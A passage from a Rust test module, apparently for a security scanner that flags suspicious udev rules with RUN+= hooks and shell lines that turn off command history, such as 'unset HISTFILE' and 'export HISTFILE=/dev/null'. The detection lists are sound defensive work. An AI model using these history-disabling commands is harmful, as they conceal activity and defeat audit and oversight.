            assert_eq!(run(&format!("udev-bad-{i}"), &format!("ACTION==\"add\", {r}\n")).status, Status::Fail, "{r}");
        }
        assert_eq!(run("udev-local", "ACTION==\"add\", RUN+=\"/bin/sh /usr/local/bin/hook\"\n").status, Status::Warn, "an admin's own, to review");
        let stock = "SUBSYSTEM==\"block\", IMPORT{program}=\"ata_id --export $devnode\"\nACTION==\"add\", RUN+=\"/bin/sh -c 'echo 1 > /sys/$devpath/x'\"\nPROGRAM=\"/usr/lib/udev/ata_id /usr/lib/udev/evil\"\n";
        assert_eq!(run("udev-ok", stock).status, Status::Pass);
    }

    /// History turned off, in the ways seen in the wild, and lines that only look like it.
    #[test]
    fn history_lines() {
        for l in ["export HISTFILE=/dev/null", "unset HISTFILE", "HISTSIZE=0", "export HISTFILESIZE='0'", "set +o history", "HISTFILE=", "SAVEHIST=0 # zsh", "cd /x; unset HISTFILE"] {
            assert!(history_off(l).is_some(), "{l}");
        }
        for l in ["HISTSIZE=1000", "# unset HISTFILE", "HISTFILE=~/.bash_history", "echo HISTSIZE=0x", "HISTCONTROL=ignoreboth"] {
            assert!(history_off(l).is_none(), "{l}");
        }
    }
}
